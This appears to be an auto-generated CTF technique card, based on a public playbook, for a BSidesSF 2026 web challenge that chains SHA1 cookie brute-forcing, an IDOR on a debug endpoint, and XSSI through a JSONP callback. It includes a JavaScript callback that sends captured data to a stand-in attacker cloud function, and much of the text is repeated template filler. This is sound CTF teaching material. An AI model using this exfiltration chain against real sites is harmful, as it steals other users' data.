# CTF Web - Advanced Client-Side Attacks - XSSI via JSONP Callback with Cloud Function Exfiltration (BSidesSF 2026)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8D62B2C95AC3B6EC`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#xssi-via-jsonp-callback-with-cloud-function-exfiltration-bsidessf-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(three-questions-3): Multi-stage attack chain: 1. Cookie hash inversion: User ID cookie is SHA1(numeric_id) where ID is a small integer (1-100000). Brute-force the hash to recover the numeric ID. 2. IDOR on debug endpoint: /debug/game-state?user_id= returns game state (discovered via HTML comments + robots.txt). 3. XSSI exfiltration: The admin's game state is exfiltrated via Cross-Site Script Inclusion. A JSONP-like endpoint (/characters.js?callback=leak) wraps response data in a function call. Inject a tag via an admin message feature that loads this endpoint with a custom callback, which forwards the data to an attacker-controlled cloud function.

## Concept

Apply the documented XSSI via JSONP Callback with Cloud Function Exfiltration (BSidesSF 2026) technique when a challenge shows the same pattern.

## Objective

Apply the documented XSSI via JSONP Callback with Cloud Function Exfiltration (BSidesSF 2026) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- (three-questions-3): Multi-stage attack chain: 1. Cookie hash inversion: User ID cookie is SHA1(numeric_id) where ID is a small integer (1-100000). Brute-force the hash to recover
- XSSI via JSONP Callback with Cloud Function Exfiltration (BSidesSF 2026)

## Tools

python

## Phases

### analysis: Recognize XSSI via JSONP Callback with Cloud Function Exfiltration (BSidesSF 2026)

(three-questions-3): Multi-stage attack chain: 1. Cookie hash inversion: User ID cookie is SHA1(numeric_id) where ID is a small integer (1-100000). Brute-force the hash to recover the numeric ID. 2. IDOR on debug endpoint: /debug/game-state?user_id= returns game state (discovered via HTML comments + robots.txt). 3. XSSI exfiltration: The admin's game state is exfiltrated via Cross-Site Script Inclusion. A JSONP-like endpoint (/characters.js?callback=leak) wraps response data in a function call. Inject a tag via an admin message feature that loads this endpoint with a custom callback, which forwards the data to an attacker-controlled cloud function.

### exploitation: XSSI via JSONP Callback with Cloud Function Exfiltration (BSidesSF 2026)

Apply the documented xssi via jsonp callback with cloud function exfiltration (bsidessf 2026) technique with challenge-specific parameters and inspect the result.

Documented artifact:

function leak(data) {
    // Exfiltrate to attacker's cloud function
    new Image().src = "https://attacker.cloudfunctions.net/exfil?d=" +
        encodeURIComponent(JSON.stringify(data));
}

### analysis: XSSI via JSONP Callback with Cloud Function Exfiltration (BSidesSF 2026) (implementation 2)

Apply the documented xssi via jsonp callback with cloud function exfiltration (bsidessf 2026) technique with challenge-specific parameters and inspect the result.

```python
# Step 1: Brute-force SHA1 cookie to recover numeric user ID
import hashlib

cookie_hash = "a1b2c3d4..."  # From document.cookie
for i in range(1, 100001):
    if hashlib.sha1(str(i).encode()).hexdigest() == cookie_hash:
        print(f"User ID: {i}")
        break

# Step 2: Access debug endpoint
# GET /debug/game-state?user_id={recovered_id}
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side-advanced.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#xssi-via-jsonp-callback-with-cloud-function-exfiltration-bsidessf-2026

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
